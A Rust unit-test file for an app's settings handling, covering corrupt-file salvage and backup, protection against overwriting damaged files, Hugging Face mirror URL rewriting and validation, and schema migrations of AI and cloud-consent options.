    use super::{load_settings_with, salvage_settings, write_settings_file, CURRENT_SCHEMA};

    /// The production load path without an app: the same reader, migrator
    /// and save routine as `read_unlocked`, on a file of the test's choosing.
    fn load_settings_file(p: &std::path::Path) -> super::Settings {
        load_settings_with(p, |settings| write_settings_file(p, settings), |_| ()).unwrap()
    }

    fn temp_settings_path(tag: &str) -> std::path::PathBuf {
        let dir =
            std::env::temp_dir().join(format!("vd-settings-recovery-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("create temp dir");
        dir.join("settings.json")
    }

    fn corrupt_backups(path: &std::path::Path) -> usize {
        std::fs::read_dir(path.parent().unwrap())
            .expect("list temp dir")
            .flatten()
            .filter(|entry| entry.file_name().to_string_lossy().contains("corrupt"))
            .count()
    }

    /// Take every backup name a rename may pick right now with a folder, so
    /// moving the damaged file aside fails the way a permission problem does.
    fn take_backup_names(path: &std::path::Path) {
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .expect("clock")
            .as_secs() as i64;
        for offset in -2..=2 {
            std::fs::create_dir(path.with_extension(format!("json.corrupt-{}", now + offset)))
                .expect("take the backup name with a folder");
        }
    }

    #[test]
    fn salvage_keeps_valid_fields_and_drops_broken_ones() {
        // A corrupt file whose JSON still parses: the valid key must survive,
        // the mistyped one must fall back to its default.
        let raw = r#"{"model_language": "ru", "translate_to": 123}"#;
        let salvaged = salvage_settings(raw).expect("salvage should succeed");
        assert_eq!(salvaged.model_language.as_deref(), Some("ru"));
        assert_ne!(format!("{:?}", salvaged.translate_to), "123");
        assert_eq!(
            salvaged.translate_to,
            super::Settings::default().translate_to
        );
    }

    #[test]
    fn salvage_returns_none_for_unparseable_json() {
        assert!(salvage_settings("{not json").is_none());
    }

    #[test]
    fn salvaged_settings_are_written_back_and_survive_the_next_load() {
        // #657: the schema is current, so no migration would ever save the
        // salvaged values. They used to live in memory only, and the next
        // reader found no file and fell back to defaults.
        let path = temp_settings_path("salvage");
        std::fs::write(
            &path,
            format!(
                r#"{{"schema_version": {CURRENT_SCHEMA}, "model_language": "ru", "translate_to": 123}}"#
            ),
        )
        .expect("write corrupt settings");
        let first = load_settings_file(&path);
        assert_eq!(first.model_language.as_deref(), Some("ru"));
        assert!(path.exists(), "salvaged values must be written back");
        assert_eq!(corrupt_backups(&path), 1, "the corrupt original is kept");
        let second = load_settings_file(&path);
        assert_eq!(
            second.model_language.as_deref(),
            Some("ru"),
            "the next load must read the restored file"
        );
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn valid_settings_file_is_left_untouched() {
        let path = temp_settings_path("valid");
        let raw = format!(r#"{{"schema_version": {CURRENT_SCHEMA}, "model_language": "en"}}"#);
        std::fs::write(&path, &raw).expect("write settings");
        let settings = load_settings_file(&path);
        assert_eq!(settings.model_language.as_deref(), Some("en"));
        assert_eq!(std::fs::read_to_string(&path).unwrap(), raw);
        assert_eq!(corrupt_backups(&path), 0);
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn old_schema_is_migrated_and_saved() {
        let path = temp_settings_path("migrate");
        std::fs::write(&path, r#"{"schema_version": 3, "model_language": "de"}"#)
            .expect("write old settings");
        let settings = load_settings_file(&path);
        assert_eq!(settings.schema_version, Some(CURRENT_SCHEMA));
        assert_eq!(settings.model_language.as_deref(), Some("de"));
        let saved = std::fs::read_to_string(&path).expect("migrated file is written");
        assert!(saved.contains(&format!("\"schema_version\": {CURRENT_SCHEMA}")));
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn missing_file_yields_defaults_and_is_initialised() {
        // First start: defaults are migrated to the current schema and saved,
        // exactly as before the recovery change.
        let path = temp_settings_path("missing");
        let settings = load_settings_file(&path);
        assert_eq!(
            settings.model_language,
            super::Settings::default().model_language
        );
        assert_eq!(settings.schema_version, Some(CURRENT_SCHEMA));
        assert!(path.exists());
        assert_eq!(corrupt_backups(&path), 0);
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn recovery_reports_the_backup_once_and_only_for_a_corrupt_file() {
        let path = temp_settings_path("report");
        let mut reports = Vec::new();
        std::fs::write(&path, r#"{"schema_version": 6, "model_language": "ru"}"#)
            .expect("write valid settings");
        load_settings_with(&path, |_| Ok(()), |backup| reports.push(backup)).expect("valid file");
        assert!(reports.is_empty(), "a valid file is not a recovery");

        std::fs::write(&path, r#"{"schema_version": 6, "model_language": 123}"#)
            .expect("write corrupt settings");
        let settings = load_settings_with(&path, |_| Ok(()), |backup| reports.push(backup))
            .expect("salvaged file");
        assert_eq!(
            settings.model_language,
            super::Settings::default().model_language
        );
        assert_eq!(reports.len(), 1);
        let backup = reports[0]
            .as_deref()
            .expect("the backup of the corrupt original");
        assert!(backup.exists());
        assert!(backup
            .file_name()
            .map(|name| name.to_string_lossy().contains("settings.json.corrupt-"))
            .unwrap_or(false));
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn a_stuck_corrupt_file_is_reported_without_a_backup() {
        let path = temp_settings_path("stuck-report");
        std::fs::write(&path, b"{not json").expect("write corrupt settings");
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .expect("clock")
            .as_secs() as i64;
        for offset in -2..=2 {
            std::fs::create_dir(path.with_extension(format!("json.corrupt-{}", now + offset)))
                .expect("take the backup name with a folder");
        }
        let mut reports = 0usize;
        load_settings_with(&path, |_| Ok(()), |_| reports += 1).expect("salvaged values");
        assert_eq!(reports, 1, "the user learns why nothing is saved");
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn the_settings_lock_recovers_from_a_panic() {
        // #719: a panic while the lock was held must not leave settings
        // unreadable until the app is restarted.
        let panicked = std::thread::spawn(|| {
            let _guard = super::lock_settings();
            panic!("boom");
        });
        assert!(panicked.join().is_err());
        let _guard = super::lock_settings();
        let path = temp_settings_path("poisoned-lock");
        std::fs::write(&path, "{}").expect("write settings");
        let settings = load_settings_file(&path);
        assert_eq!(settings.schema_version, Some(super::CURRENT_SCHEMA));
        drop(_guard);
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn a_stuck_file_is_still_migrated_in_memory() {
        // A schema-2 file with assistant_voice_commands on. It cannot be
        // moved aside (its field translate_to has the wrong type), but the
        // session must still see the single AI master switch enabled.
        let path = temp_settings_path("stuck-migrate");
        std::fs::write(
            &path,
            b"{\"schema_version\": 2, \"assistant_voice_commands\": true, \"postprocess_enabled\": false, \"translate_to\": 123}",
        )
        .expect("write old schema");
        take_backup_names(&path);
        let before = std::fs::read_to_string(&path).expect("read the original");
        let settings = load_settings_file(&path);
        assert_eq!(settings.ai_processing_enabled, Some(true));
        assert_eq!(settings.ai_commands, Some(true));
        assert_eq!(
            std::fs::read_to_string(&path).expect("read again"),
            before,
            "nothing may be saved over the stuck original"
        );
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn a_later_save_never_overwrites_a_damaged_file_without_a_backup() {
        // The load path could not move the damaged file aside; a later
        // settings change must not write over it either. While the backup
        // name is taken the save is refused and the original stays intact.
        let path = temp_settings_path("stuck-save");
        std::fs::write(&path, b"{not json").expect("write corrupt settings");
        take_backup_names(&path);
        let before = std::fs::read_to_string(&path).expect("read the original");
        let result = write_settings_file(&path, &super::Settings::default());
        assert!(
            result.is_err(),
            "a save over a damaged file without a backup must fail"
        );
        assert_eq!(std::fs::read_to_string(&path).expect("read again"), before);
        // Once a backup name is free the save moves the damage aside and
        // keeps a copy of it.
        let parent = path.parent().unwrap();
        for entry in std::fs::read_dir(parent).expect("list").flatten() {
            if entry.file_name().to_string_lossy().contains("corrupt") {
                std::fs::remove_dir_all(entry.path()).expect("free the backup name");
            }
        }
        write_settings_file(&path, &super::Settings::default()).expect("save with a backup");
        assert!(serde_json::from_str::<super::Settings>(
            &std::fs::read_to_string(&path).expect("read the new file")
        )
        .is_ok());
        assert_eq!(corrupt_backups(&path), 1, "the damaged original is kept");
        let _ = std::fs::remove_dir_all(parent);
    }

    #[test]
    fn a_corrupt_file_that_cannot_be_moved_aside_is_never_overwritten() {
        // The original stays in place when the rename fails (a backup name
        // that is taken, a permission problem): the salvaged defaults are
        // returned in memory, but saving them would destroy the only copy
        // of the user's settings.
        let path = temp_settings_path("stuck");
        std::fs::write(&path, b"{not json").expect("write corrupt settings");
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .expect("clock")
            .as_secs() as i64;
        for offset in -2..=2 {
            std::fs::create_dir(path.with_extension(format!("json.corrupt-{}", now + offset)))
                .expect("take the backup name with a folder");
        }
        let before = std::fs::read_to_string(&path).expect("read the original");
        let mut saved = false;
        let settings = load_settings_with(
            &path,
            |settings| {
                saved = true;
                write_settings_file(&path, settings)
            },
            |_| (),
        )
        .expect("the salvaged values are still returned");
        assert!(!saved, "nothing may be saved over the stuck original");
        assert_eq!(std::fs::read_to_string(&path).expect("read again"), before);
        assert_eq!(
            settings.model_language,
            super::Settings::default().model_language
        );
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn unreadable_file_is_an_error_and_is_never_saved_over() {
        // A transient read failure must not make the caller write defaults.
        let path = temp_settings_path("unreadable");
        std::fs::create_dir(&path).expect("a directory cannot be read as a file");
        let mut saved = false;
        let result = load_settings_with(
            &path,
            |_| {
                saved = true;
                Ok(())
            },
            |_| (),
        );
        assert!(result.is_err());
        assert!(!saved);
        assert!(path.is_dir());
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }

    #[test]
    fn unparseable_file_is_kept_as_backup_and_defaults_written() {
        let path = temp_settings_path("garbage");
        std::fs::write(&path, "{not json").expect("write garbage");
        let settings = load_settings_file(&path);
        assert_eq!(
            settings.model_language,
            super::Settings::default().model_language
        );
        assert!(path.exists());
        assert_eq!(corrupt_backups(&path), 1);
        let _ = std::fs::remove_dir_all(path.parent().unwrap());
    }
}

#[cfg(test)]
mod hf_tests {
    use super::*;

    #[test]
    fn mirror_rewrites_huggingface_urls() {
        let mut settings = Settings::default();
        settings.hf_endpoint = Some("https://hf-mirror.example".into());
        assert_eq!(
            hf_url(
                &settings,
                "https://huggingface.co/org/repo/resolve/main/a.gguf"
            ),
            "https://hf-mirror.example/org/repo/resolve/main/a.gguf"
        );
        assert_eq!(
            hf_url(&settings, "https://example.com/model.gguf"),
            "https://example.com/model.gguf"
        );
    }

    #[test]
    fn no_mirror_keeps_the_url() {
        let settings = Settings::default();
        assert_eq!(
            hf_url(&settings, "https://huggingface.co/org/repo"),
            "https://huggingface.co/org/repo"
        );
    }

    #[test]
    fn mirror_must_be_https_without_credentials() {
        assert!(valid_hf_endpoint("https://hf-mirror.example").is_some());
        assert!(valid_hf_endpoint("https://hf-mirror.example/").is_some());
        assert!(valid_hf_endpoint("http://hf-mirror.example").is_none());
        assert!(valid_hf_endpoint("https://user:pass@hf.example").is_none());
        assert!(valid_hf_endpoint("https://hf.example/?x=1").is_none());
        assert!(valid_hf_endpoint("   ").is_none());
    }
}

#[cfg(test)]
mod ai_migration_tests {
    use super::{migrate_settings, Settings, CURRENT_SCHEMA};

    #[test]
    fn polish_users_keep_ai_processing_on() {
        let mut s = Settings {
            schema_version: Some(2),
            postprocess_enabled: Some(true),
            assistant_voice_commands: Some(true),
            ..Default::default()
        };
        assert!(migrate_settings(&mut s));
        assert_eq!(s.schema_version, Some(CURRENT_SCHEMA));
        assert_eq!(s.ai_processing_enabled, Some(true));
        assert_eq!(s.ai_polish, Some(true));
        assert_eq!(s.ai_commands, Some(true));
    }

    #[test]
    fn fresh_defaults_keep_ai_processing_off() {
        let mut s = Settings::default();
        assert!(migrate_settings(&mut s));
        assert_eq!(s.ai_processing_enabled, Some(false));
    }

    #[test]
    fn keep_model_loaded_is_unset_by_default_and_stored_as_chosen() {
        let mut s = Settings::default();
        assert_eq!(s.model_keep_loaded, None);
        assert!(migrate_settings(&mut s));
        assert_eq!(s.model_keep_loaded, None);
        s.model_keep_loaded = Some(true);
        let stored: Settings = serde_json::from_str(&serde_json::to_string(&s).unwrap()).unwrap();
        assert_eq!(stored.model_keep_loaded, Some(true));
        // Older settings files leave the switch to the RAM-based default.
        let legacy: Settings = serde_json::from_str("{}").unwrap();
        assert_eq!(legacy.model_keep_loaded, None);
    }

    #[test]
    fn preload_model_defaults_on_and_persists_when_turned_off() {
        let mut s = Settings::default();
        assert_eq!(s.preload_model, None);
        assert!(s.preload_model_enabled());
        s.preload_model = Some(false);
        let stored: Settings = serde_json::from_str(&serde_json::to_string(&s).unwrap()).unwrap();
        assert_eq!(stored.preload_model, Some(false));
        assert!(!stored.preload_model_enabled());
        let legacy: Settings = serde_json::from_str("{}").unwrap();
        assert!(legacy.preload_model_enabled());
    }

    #[test]
    fn cloud_consent_migration_matches_the_configured_provider() {
        let mut remote = Settings {
            schema_version: Some(3),
            postprocess_enabled: Some(true),
            postprocess_provider: Some("openai".into()),
            ..Default::default()
        };
        assert!(migrate_settings(&mut remote));
        assert_eq!(remote.cloud_consent.as_deref(), Some("always"));

        let mut local = Settings {
            schema_version: Some(3),
            postprocess_enabled: Some(true),
            postprocess_provider: Some("voicedeck-local".into()),
            ..Default::default()
        };
        migrate_settings(&mut local);
        assert_eq!(local.cloud_consent.as_deref(), Some("never"));

        let mut remote_off = Settings {
            schema_version: Some(3),
            postprocess_enabled: Some(false),
            postprocess_provider: Some("openai".into()),
            ..Default::default()
        };
        migrate_settings(&mut remote_off);
        assert_eq!(remote_off.cloud_consent.as_deref(), Some("never"));
    }

    #[test]
    fn cloud_consent_migration_reads_custom_urls() {
        let mut remote = Settings {
            schema_version: Some(3),
            postprocess_enabled: Some(true),
            postprocess_provider: Some("custom".into()),
            postprocess_url: Some("https://api.example.com/v1/chat/completions".into()),
            ..Default::default()
        };
        migrate_settings(&mut remote);
        assert_eq!(remote.cloud_consent.as_deref(), Some("always"));

        let mut loopback = Settings {
            schema_version: Some(3),
            postprocess_enabled: Some(true),
            postprocess_provider: Some("custom".into()),
            postprocess_url: Some("http://127.0.0.1:11434/v1/chat/completions".into()),
            ..Default::default()
        };
        migrate_settings(&mut loopback);
        assert_eq!(loopback.cloud_consent.as_deref(), Some("never"));
    }

    #[test]
    fn assistant_only_users_with_explicit_polish_off_keep_commands() {
        let mut s = Settings {
            schema_version: Some(2),
            postprocess_enabled: Some(false),
            assistant_voice_commands: Some(true),
            ..Default::default()
        };
        assert!(migrate_settings(&mut s));
        assert_eq!(s.ai_processing_enabled, Some(true));
        assert_eq!(s.ai_commands, Some(true));
    }

    #[test]
    fn cloud_consent_migration_uses_an_overridden_remote_url() {
        let mut s = Settings {
            schema_version: Some(3),
            postprocess_enabled: Some(true),
            postprocess_provider: Some("ollama".into()),
            postprocess_url: Some("https://remote.example/v1/chat/completions".into()),
            ..Default::default()
        };
        assert!(migrate_settings(&mut s));
        assert_eq!(s.cloud_consent.as_deref(), Some("always"));
    }

    #[test]
    fn assistant_only_users_are_not_downgraded() {
        let mut s = Settings {
            schema_version: Some(2),
            postprocess_enabled: None,
            assistant_voice_commands: Some(true),
            ..Default::default()
        };
        assert!(migrate_settings(&mut s));
        assert_eq!(s.ai_processing_enabled, Some(true));
    }
}

#[cfg(test)]
mod migration_tests {
    use super::*;

    #[test]
    fn v1_translate_flag_becomes_a_target() {
        let mut settings = Settings {
            schema_version: None,
            translate_to_english: Some(true),
            translate_to: None,
            ..Settings::default()
        };
        assert!(migrate_settings(&mut settings));
        assert_eq!(settings.translate_to.as_deref(), Some("en"));
        assert_eq!(settings.schema_version, Some(CURRENT_SCHEMA));
    }

    #[test]
    fn an_explicit_target_is_kept() {
        let mut settings = Settings {
            schema_version: None,
            translate_to_english: Some(true),
            translate_to: Some("de".into()),
            ..Settings::default()
        };
        assert!(migrate_settings(&mut settings));
        assert_eq!(settings.translate_to.as_deref(), Some("de"));
    }

    #[test]
    fn a_newer_schema_is_left_alone() {
        let mut settings = Settings {
            schema_version: Some(CURRENT_SCHEMA + 1),
            translate_to_english: Some(true),
            translate_to: None,
            ..Settings::default()
        };
        assert!(!migrate_settings(&mut settings));
        assert_eq!(settings.translate_to, None);
    }
}
